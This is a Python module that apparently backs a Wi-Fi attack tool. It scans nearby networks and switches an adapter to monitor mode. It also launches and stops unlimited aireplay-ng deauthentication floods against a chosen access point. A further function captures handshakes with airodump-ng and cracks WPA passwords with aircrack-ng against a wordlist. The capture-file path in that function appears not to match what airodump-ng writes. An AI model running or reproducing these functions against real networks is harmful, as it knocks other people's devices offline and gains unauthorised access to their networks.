import os
import subprocess
import threading
import time
import psutil
from pydbus import SystemBus


latest_networks = []
deauth_process = None
deauth_output_buffer = []


def frequency_to_channel(freq):
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    elif freq == 2484:
        return 14
    elif 5000 <= freq <= 5895:
        return (freq - 5000) // 5
    elif 5925 <= freq <= 7125:
        return (freq - 5955) // 5
    else:
        return None


def scan_wifi():
    try:
        bus = SystemBus()
        nm = bus.get("org.freedesktop.NetworkManager")
        devices = nm.GetDevices()

        wifi_device = None
        for dev_path in devices:
            dev = bus.get('.NetworkManager', dev_path)
            if dev.DeviceType == 2:
                wifi_device = dev
                break

        if not wifi_device:
            return []

        wifi_device.RequestScan({})
        time.sleep(2)
        aps = wifi_device.GetAccessPoints()
        networks = []
        for ap_path in aps:
            ap = bus.get('.NetworkManager', ap_path)
            ssid = bytes(ap.Ssid).decode('utf-8', errors='ignore')
            bssid = ap.HwAddress
            signal = ap.Strength
            freq = ap.Frequency
            security = "WPA" if ap.Flags & 0x2 else "OPEN"
            networks.append({
                'SSID': ssid,
                'BSSID': bssid,
                'SIGNAL': signal,
                'CHAN': frequency_to_channel(freq),
                'FREQ': freq,
                'BARS': '',
                'SECURITY': security
            })
        return networks
    except Exception as e:
        return {'error': str(e)}


def continuous_scan_loop():
    global latest_networks
    while True:
        latest_networks = scan_wifi()
        print("Latest scan:", latest_networks)
        print("-" * 40)
        time.sleep(6)


def start_scan_thread():
    t = threading.Thread(target=continuous_scan_loop, daemon=True)
    t.start()
    return t


def get_latest_networks():
    """Get the latest scanned networks."""
    return latest_networks


def enable_monitor_mode(interface='wlx6083e7ede3ca'):
    try:
        subprocess.run(['sudo', 'systemctl', 'stop', 'NetworkManager'], check=True)
        subprocess.run(['sudo', 'ifconfig', interface, 'down'], check=True)
        subprocess.run(['sudo', 'iwconfig', interface, 'mode', 'monitor'], check=True)
        subprocess.run(['sudo', 'ifconfig', interface, 'up'], check=True)
        return {"status": "success", "message": f"Monitor mode enabled on {interface}"}
    except subprocess.CalledProcessError as e:
        return {"status": "error", "message": str(e)}


def disable_monitor_mode(interface='wlx6083e7ede3ca'):
    try:
        subprocess.run(['sudo', 'ifconfig', interface, 'down'], check=True)
        subprocess.run(['sudo', 'iwconfig', interface, 'mode', 'managed'], check=True)
        subprocess.run(['sudo', 'ifconfig', interface, 'up'], check=True)
        subprocess.run(['sudo', 'service', 'NetworkManager', 'restart'], check=True)
        return {"status": "success", "message": f"Back to managed mode on {interface}"}
    except subprocess.CalledProcessError as e:
        return {"status": "error", "message": str(e)}


def run_deauth_attack(bssid, channel, interface='wlx6083e7ede3ca', count=0):
    global deauth_process, deauth_output_buffer
    deauth_output_buffer = []
    try:
        subprocess.run(['sudo', 'iwconfig', interface, 'channel', str(channel)], check=True)
        proc = subprocess.Popen(
            ['sudo', 'aireplay-ng', '--deauth', str(count), '-a', bssid, interface],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1
        )
        deauth_process = proc

        def read_output():
            for line in proc.stdout:
                deauth_output_buffer.append(line)

        t = threading.Thread(target=read_output, daemon=True)
        t.start()

        proc.wait()
        t.join(timeout=1)
        result = {
            'status': 'success' if proc.returncode == 0 else 'error',
            'message': 'Deauth attack finished' if proc.returncode == 0 else 'Deauth attack failed',
            'output': ''.join(deauth_output_buffer)
        }
        deauth_process = None
        return result
    except subprocess.CalledProcessError as e:
        deauth_process = None
        return {'status': 'error', 'message': 'Deauth attack failed', 'error': str(e)}


def stop_deauth_attack():
    global deauth_process
    proc = deauth_process
    if proc and proc.poll() is None:
        try:
            parent = psutil.Process(proc.pid)
            for child in parent.children(recursive=True):
                child.terminate()
            parent.terminate()
            gone, alive = psutil.wait_procs([parent], timeout=2)
            for p in alive:
                for child in p.children(recursive=True):
                    child.kill()
                p.kill()
            if proc:
                proc.wait(timeout=2)
            deauth_process = None
            return {'status': 'success', 'message': 'Deauth attack stopped', 'output': ''.join(deauth_output_buffer)}
        except Exception as e:
            deauth_process = None
            return {'status': 'error', 'message': f'Failed to stop deauth: {e}', 'output': ''.join(deauth_output_buffer)}
    else:
        deauth_process = None
        return {'status': 'error', 'message': 'No deauth attack running', 'output': ''.join(deauth_output_buffer)}


def crack_wifi_handshake(bssid, channel, essid=None, interface='wlx6083e7ede3ca'):
    wordlist_path = os.path.join(os.path.dirname(os.path.dirname(__file__)), 'wordlist.txt')
    try:
        subprocess.run(['sudo', 'iwconfig', interface, 'channel', str(channel)], check=True)
        cap_file = f"/tmp/{essid or 'handshake'}.cap"
        dump_proc = subprocess.Popen([
            'sudo', 'airodump-ng',
            '--bssid', bssid,
            '-c', str(channel),
            '-w', cap_file.replace('.cap', ''),
            interface
        ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(30)
        dump_proc.terminate()
        time.sleep(2)
        cap_path = cap_file
        crack_result = subprocess.run([
            'sudo', 'aircrack-ng',
            '-w', wordlist_path,
            '--bssid', bssid,
            cap_path
        ], capture_output=True, text=True)

        output = crack_result.stdout
        found = None
        for line in output.splitlines():
            if "KEY FOUND!" in line:
                found = line.split("[ ", 1)[1].split(" ]", 1)[0]
                break
        if found:
            return {'status': 'success', 'password': found}
        else:
            return {'status': 'error', 'message': 'Password not found', 'output': output}
    except subprocess.CalledProcessError as e:
        return {'status': 'error', 'message': str(e)}


